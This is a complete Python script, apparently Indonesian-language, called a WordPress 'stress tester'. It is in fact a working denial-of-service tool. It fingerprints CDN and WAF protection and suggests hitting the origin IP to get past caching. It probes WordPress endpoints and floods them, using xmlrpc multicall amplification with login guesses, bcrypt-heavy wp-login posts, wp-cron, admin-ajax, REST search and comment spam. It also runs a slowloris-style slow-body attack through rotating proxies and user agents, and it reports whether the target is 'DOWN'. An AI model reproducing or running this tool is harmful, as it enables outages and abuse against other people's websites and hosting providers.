#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
wp_dos.py — stress tester khusus WordPress (auto-detect vektor + auto-tune)

    pip install requests
    python3 wp_dos.py --url https://target.com --dry-run
    python3 wp_dos.py --url https://target.com
    python3 wp_dos.py --url https://target.com --mode xmlrpc --multicall 400
    python3 wp_dos.py --url https://target.com --origin 1.2.3.4 --proxies p.txt

Vektor: admin-ajax, wp-cron, xmlrpc(multicall), search, wp-login(bcrypt),
wp-json REST, wp-comments-post. Bobot dipilih otomatis dari hasil probing.
"""

import argparse, json, random, socket, ssl, string, sys, threading, time, urllib.parse
from collections import Counter, deque

import requests, urllib3
from requests.adapters import HTTPAdapter
urllib3.disable_warnings()

STOP = threading.Event(); LOCK = threading.Lock()
R,G,Y,B,M,DIM,BOLD,X = ("\033[91m","\033[92m","\033[93m","\033[94m","\033[95m","\033[2m","\033[1m","\033[0m")
COLOR = True
def paint(c,t): return f"{c}{t}{X}" if COLOR else t

UA = [
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
 "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
]
def rnd(n=8): return "".join(random.choices(string.ascii_lowercase+string.digits, k=n))


class Stats:
    def __init__(self):
        self.ok=0; self.fail=0; self.codes=Counter(); self.lat=deque(maxlen=400)
        self.win=deque(maxlen=200); self.bytes=0; self.t0=time.time()
        self.prev_ok=0; self.prev_t=self.t0; self.rps=0.0; self.vec=Counter()
    def hit(self, ok, code=None, latency=0.0, nbytes=0, vec=None):
        with LOCK:
            self.ok += ok; self.fail += (not ok)
            if code is not None: self.codes[code]+=1
            if latency: self.lat.append(latency)
            if vec: self.vec[vec]+=1
            self.win.append(1 if ok else 0); self.bytes += nbytes
    def err_ratio(self, n=60):
        with LOCK:
            w=list(self.win)[-n:]
            return 0.0 if not w else 1-sum(w)/len(w)
    def snap(self):
        with LOCK:
            now=time.time(); dt=now-self.prev_t
            if dt>=0.5:
                self.rps=(self.ok-self.prev_ok)/dt; self.prev_ok,self.prev_t=self.ok,now
            avg=sum(self.lat)/len(self.lat) if self.lat else 0
            return (self.ok,self.fail,self.rps,avg*1000,dict(self.codes),dict(self.vec),
                    self.bytes,now-self.t0)
STATS = Stats()


class Sem:
    def __init__(self,n): self.n=n; self.cur=n; self.c=threading.Condition()
    def acquire(self):
        with self.c:
            while self.cur<=0 and not STOP.is_set(): self.c.wait(0.3)
            self.cur-=1
    def release(self):
        with self.c: self.cur+=1; self.c.notify()
    def set(self,n):
        with self.c:
            n=max(1,int(n)); self.n=max(self.n,n)
            self.cur=max(1,min(n,n if n>self.cur else self.cur)); self.c.notify_all()
    def get(self):
        with self.c: return self.n


# ---------------------------------------------------------------- deteksi ----
def fingerprint(session, base, args):
    info={"server":"?","cdn":None,"cache":False,"waf":None,"wp":False,"status":0}
    try:
        r=session.get(base, timeout=args.timeout, allow_redirects=True)
        h={k.lower():v for k,v in r.headers.items()}
        info["server"]=h.get("server","?"); info["status"]=r.status_code
        if any(k in h for k in ("cf-ray","x-sucuri-id","x-akamai-transformed","x-fastly-request-id","x-azure-ref")):
            info["cdn"]=", ".join(k for k in h if k in ("cf-ray","x-sucuri-id","x-akamai-transformed","x-fastly-request-id","x-azure-ref"))
        if h.get("age") or h.get("x-cache") or "hit" in h.get("x-litespeed-cache","") \
           or "hit" in h.get("cf-cache-status","").lower() or h.get("x-wp-cf-super-cache"):
            info["cache"]=True
        if "wordfence" in r.text.lower() or h.get("cf-mitigated"): info["waf"]="wordfence/cloudflare"
        elif h.get("x-powered-by"): info["waf"]=h["x-powered-by"]
        low=r.text.lower()
        info["wp"] = ("wp-content" in low or "wp-includes" in low
                      or "/wp-json" in low or "wp-login.php" in low)
    except Exception as e:
        info["error"]=str(e)
    return info


def probe(session, base, args):
    """Cek vektor mana yang hidup. Kembalikan dict bobot."""
    v={}
    def get(path, **kw):
        try: return session.get(base+path, timeout=args.timeout, allow_redirects=True, **kw)
        except Exception: return None

    r=get("/wp-login.php")
    v["login"]=(r is not None and r.status_code==200 and "user_login" in r.text)

    r=get("/wp-cron.php?doing_wp_cron=1")
    v["cron"]=(r is not None and r.status_code in (200,204))

    r=get("/wp-admin/admin-ajax.php?action="+rnd(6))
    v["ajax"]=(r is not None and r.status_code in (200,400) and "404" not in r.text[:200])

    r=get("/?s="+rnd(6)+"&_="+rnd(6))
    v["search"]=(r is not None and r.status_code==200)

    r=get("/wp-json/")
    v["rest"]=(r is not None and r.status_code==200 and "namespace" in r.text[:400])

    r=get("/wp-comments-post.php")
    v["comments"]=(r is not None and r.status_code in (200,405))

    # XML-RPC: butuh POST; lalu uji multicall
    v["xmlrpc"]=False
    xml_ok=False
    try:
        r=session.post(base+"/xmlrpc.php",
            data='<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>',
            headers={"Content-Type":"text/xml"}, timeout=args.timeout)
        xml_ok = r.status_code==200 and "methodResponse" in r.text
    except Exception: pass
    if xml_ok:
        try:
            r=session.post(base+"/xmlrpc.php", data=xmlrpc_payload(2),
                           headers={"Content-Type":"text/xml"}, timeout=args.timeout)
            v["xmlrpc"] = "faultCode" not in r.text
        except Exception: pass
    return v


def xmlrpc_payload(n, user="admin"):
    calls="".join(
      "<value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>"
      "<member><name>params</name><value><array><data>"
      f"<value><string>{user}</string></value><value><string>{rnd(8)}</string></value>"
      "</data></array></value></member></struct></value>" for _ in range(n))
    return ('<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName>'
            f'<params><param><value><array><data>{calls}</data></array></value></param></params></methodCall>')


def weights_from(v, args):
    w={}
    if args.mode!="auto":
        w[args.mode]=1
        if args.mode not in v or not v.get(args.mode):
            print(paint(Y,f"  peringatan: {args.mode} tidak terdeteksi hidup, tetap dicoba"))
        return w
    table={"ajax":35,"xmlrpc":30,"cron":15,"search":15,"login":10,"rest":15,"comments":5}
    for k,val in table.items():
        if v.get(k): w[k]=val
    return w or {"ajax":1}


# ----------------------------------------------------------------- worker ----
def new_session(args, proxy=None):
    s=requests.Session()
    s.headers.update({"User-Agent":random.choice(UA),"Accept":"*/*",
                      "Accept-Encoding":"gzip, deflate","Connection":"keep-alive"})
    ad=HTTPAdapter(pool_connections=4,pool_maxsize=16,max_retries=0)
    s.mount("http://",ad); s.mount("https://",ad); s.verify=not args.insecure
    if proxy: s.proxies={"http":proxy,"https":proxy}
    if args.origin: s.headers["Host"]=args.hostname
    return s


def worker(ctx):
    args, sem, base = ctx["args"], ctx["sem"], ctx["base"]
    keys=list(ctx["weights"].keys()); ws=list(ctx["weights"].values())
    session=new_session(args, random.choice(ctx["proxies"]) if ctx["proxies"] else None)
    while not STOP.is_set():
        sem.acquire()
        if STOP.is_set(): sem.release(); break
        t=time.time(); vec=random.choices(keys, ws)[0]; code=None
        try:
            if vec=="xmlrpc":
                r=session.post(base+"/xmlrpc.php", data=xmlrpc_payload(args.multicall),
                               headers={"Content-Type":"text/xml"}, timeout=args.timeout)
            elif vec=="ajax":
                r=session.post(base+f"/wp-admin/admin-ajax.php?_={rnd(6)}",
                               data={"action":rnd(8),"data[rnd]":rnd(10)}, timeout=args.timeout)
            elif vec=="cron":
                r=session.get(base+f"/wp-cron.php?doing_wp_cron={time.time():.6f}{rnd(3)}",
                              timeout=args.timeout)
            elif vec=="login":
                r=session.post(base+"/wp-login.php",
                               data={"log":"admin","pwd":rnd(12),"wp-submit":"Log In",
                                     "redirect_to":"/wp-admin/","testcookie":"1"},
                               timeout=args.timeout)
            elif vec=="rest":
                r=session.get(base+f"/wp-json/wp/v2/posts?per_page=100&search={rnd(5)}&_={rnd(4)}",
                              timeout=args.timeout)
            elif vec=="comments":
                r=session.post(base+"/wp-comments-post.php",
                               data={"comment_post_ID":"1","author":rnd(6),"email":f"{rnd(4)}@x.id",
                                     "url":"","comment":rnd(30),"comment_parent":"0"},
                               timeout=args.timeout)
            else:  # search
                r=session.get(base+f"/?s={rnd(6)}&_={int(time.time()*1000)}{rnd(3)}",
                              timeout=args.timeout)
            code=r.status_code
            STATS.hit(code<400, code, time.time()-t, len(r.content) if code<400 else 0, vec)
        except Exception:
            STATS.hit(False, None, time.time()-t, 0, vec)
        finally:
            sem.release()
    session.close()


def slowbody_worker(ctx):
    args=ctx["args"]; host=ctx["host"]; port=ctx["port"]
    while not STOP.is_set():
        sock=None
        try:
            sock=socket.create_connection((host,port), timeout=args.timeout)
            if args.tls:
                c=ssl.create_default_context(); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE
                sock=c.wrap_socket(sock, server_hostname=host)
            blen=random.randint(150000,1500000)
            sock.sendall((f"POST /wp-login.php HTTP/1.1\r\nHost: {ctx['hosthdr']}\r\n"
                          f"User-Agent: {random.choice(UA)}\r\n"
                          "Content-Type: application/x-www-form-urlencoded\r\n"
                          f"Content-Length: {blen}\r\nConnection: keep-alive\r\n\r\n").encode())
            STATS.hit(True, 200, 0, 0, "slowbody")
            for _ in range(blen//10):
                if STOP.is_set(): break
                sock.sendall(b"a"*10); time.sleep(args.hold)
        except Exception:
            STATS.hit(False, None, 0, 0, "slowbody")
        finally:
            if sock:
                try: sock.close()
                except Exception: pass


# -------------------------------------------------------------- kalibrasi ----
def calibrate(base, args):
    s=new_session(args); url=base+f"/?s={rnd(5)}&_={rnd(5)}"
    base_lat=[]
    for _ in range(3):
        t=time.time()
        try: s.get(url, timeout=args.timeout)
        except Exception: pass
        base_lat.append(time.time()-t)
    bl=sorted(base_lat)[len(base_lat)//2] or 0.3
    print(paint(DIM,f"  baseline {bl*1000:.0f} ms"))
    best=2; n=2
    while n<=args.max_threads and not STOP.is_set():
        errs=hits=0; lats=[]
        def job():
            nonlocal errs,hits
            ss=new_session(args)
            for _ in range(3):
                t=time.time()
                try:
                    r=ss.get(base+f"/?s={rnd(4)}&_={rnd(4)}", timeout=args.timeout)
                    hits+=1
                    if r.status_code>=400: errs+=1
                except Exception: hits+=1; errs+=1
                lats.append(time.time()-t)
            ss.close()
        ths=[threading.Thread(target=job,daemon=True) for _ in range(n)]
        [t.start() for t in ths]; [t.join() for t in ths]
        ratio=errs/max(hits,1); med=sorted(lats)[len(lats)//2] if lats else bl
        print(paint(DIM,f"  conc={n:<4} err={ratio*100:5.1f}% lat={med*1000:6.0f} ms"))
        if ratio>0.15 or med>bl*8: break
        best=n; n*=2
    s.close()
    c=max(2,int(best*0.8)); print(paint(Y,f"  konkurensi: {c}")); return c


def controller(sem,args):
    up=0
    while not STOP.is_set():
        time.sleep(2); e=STATS.err_ratio()
        if e>0.15: sem.set(max(2,sem.get()*0.7)); up=0
        elif e<0.02:
            up+=1
            if up>=3: sem.set(min(args.max_threads, sem.get()+2)); up=0


def printer():
    spin="|/-\\"; i=0
    while not STOP.is_set():
        ok,fail,rps,lat,codes,vec,nb,up=STATS.snap()
        top=" ".join(f"{c}:{n}" for c,n in sorted(codes.items(),key=lambda x:-x[1])[:4]) or "-"
        vc=" ".join(f"{k}:{n}" for k,n in sorted(vec.items(),key=lambda x:-x[1])[:3]) or "-"
        sys.stdout.write("\r"+f"{spin[i%4]} {up:4.0f}s ok={ok} gagal={fail} rps={rps:7.1f} "
                         f"lat={lat:6.0f}ms mb={nb/1048576:6.1f} [{top}] vec[{vc}]".ljust(150))
        sys.stdout.flush(); i+=1; time.sleep(1)
    print()


# -------------------------------------------------------------------- main ---
def main():
    global COLOR
    ap=argparse.ArgumentParser(description="Stress tester khusus WordPress")
    ap.add_argument("--url", required=True)
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--max-threads", type=int, default=200)
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--hold", type=float, default=8.0)
    ap.add_argument("--multicall", type=int, default=200, help="jumlah panggilan per request xmlrpc")
    ap.add_argument("--proxies")
    ap.add_argument("--origin")
    ap.add_argument("--mode", default="auto",
        choices=["auto","ajax","xmlrpc","cron","search","login","rest","comments","slowbody"])
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--json", metavar="FILE")
    ap.add_argument("--no-color", action="store_true")
    args=ap.parse_args()

    COLOR = not args.no_color and sys.stdout.isatty()
    p=urllib.parse.urlparse(args.url)
    args.hostname=p.hostname; args.tls=(p.scheme=="https")
    host=p.hostname; port=p.port or (443 if args.tls else 80)
    base=f"{p.scheme}://{args.origin or p.hostname}" + (f":{p.port}" if p.port else "")
    if p.path and p.path!="/": base+=p.path.rstrip("/")

    s=new_session(args)
    print(paint(BOLD,"=== fingerprint ===")); print(f"target : {args.url}")
    fp=fingerprint(s, base, args)
    if fp.get("error"):
        print(paint(R,f"  gagal konek: {fp['error']}")); return 3
    print(f"  server : {fp['server']}   cdn: {fp['cdn'] or 'tidak ada'}   "
          f"cache: {'aktif' if fp['cache'] else 'tidak'}   waf: {fp['waf'] or '-'}")
    if not fp["wp"]:
        print(paint(Y,"  peringatan: indikator WordPress tidak ditemukan, lanjut saja"))
    if fp["cdn"]:
        print(paint(Y,"  di belakang CDN -> pertimbangkan --origin IP agar menembus cache"))

    print(paint(BOLD,"\n=== probing vektor ==="))
    v=probe(s, base, args); s.close()
    for k in ("ajax","xmlrpc","cron","search","login","rest","comments"):
        print(f"  {k:<10} {'HIDUP' if v.get(k) else 'mati'}")
    if not any(v.values()):
        print(paint(R,"tidak ada vektor yang merespons")); return 3

    w=weights_from(v,args)
    print(paint(DIM,"  bobot: "+", ".join(f"{k}={n}" for k,n in w.items())))

    if args.mode=="slowbody":
        conc=args.max_threads; print(paint(Y,f"\nslot socket: {conc}"))
    else:
        print(paint(BOLD,"\n=== kalibrasi ===")); conc=calibrate(base,args)
    if args.dry_run: print(paint(G,"\n[dry-run] selesai")); return 0

    sem=Sem(conc)
    ctx={"args":args,"sem":sem,"base":base,"weights":w,
         "proxies":[l.strip() for l in open(args.proxies)] if args.proxies else [],
         "host":host,"port":port,"hosthdr":args.hostname}
    print(paint(BOLD,f"\n=== serang / {conc} slot / {args.duration}s ==="))
    threading.Thread(target=printer,daemon=True).start()
    threading.Thread(target=controller,args=(sem,args),daemon=True).start()
    fn = slowbody_worker if args.mode=="slowbody" else worker
    for _ in range(conc if args.mode=="slowbody" else args.max_threads):
        threading.Thread(target=fn,args=(ctx,),daemon=True).start()
    try: time.sleep(args.duration)
    except KeyboardInterrupt: print("\n[!] stop")
    STOP.set(); time.sleep(1.2)

    ok,fail,rps,lat,codes,vec,nb,up=STATS.snap()
    print(paint(BOLD,"\n=== laporan ==="))
    print(f"durasi {up:.0f}s | ok {ok} | gagal {fail} | rps {ok/up if up else 0:.1f} | "
          f"lat {lat:.0f}ms | {nb/1048576:.1f} MB | {dict(codes) or '-'}")
    print("vektor: "+((" , ".join(f"{k}={n}" for k,n in sorted(vec.items(),key=lambda x:-x[1]))) or "-"))
    rasio=fail/(ok+fail)*100 if (ok+fail) else 0
    if 508 in codes: print(paint(R+BOLD,"terdeteksi 508 Resource Limit — akun kena limit hosting"))
    if 403 in codes: print(paint(Y,"banyak 403 — kemungkinan WAF mulai memblokir"))
    if rasio>40: print(paint(R+BOLD,"VERDICT: DOWN"))
    elif rasio>15: print(paint(Y+BOLD,"VERDICT: tertekan berat"))
    else: print(paint(G+BOLD,"VERDICT: masih hidup"))
    if args.json:
        json.dump({"url":args.url,"mode":args.mode,"ok":ok,"fail":fail,"codes":dict(codes),
                   "vektor":dict(vec)}, open(args.json,"w"), indent=2)
    return 1 if rasio>40 else 0


if __name__=="__main__":
    try: sys.exit(main())
    except KeyboardInterrupt: sys.exit(3)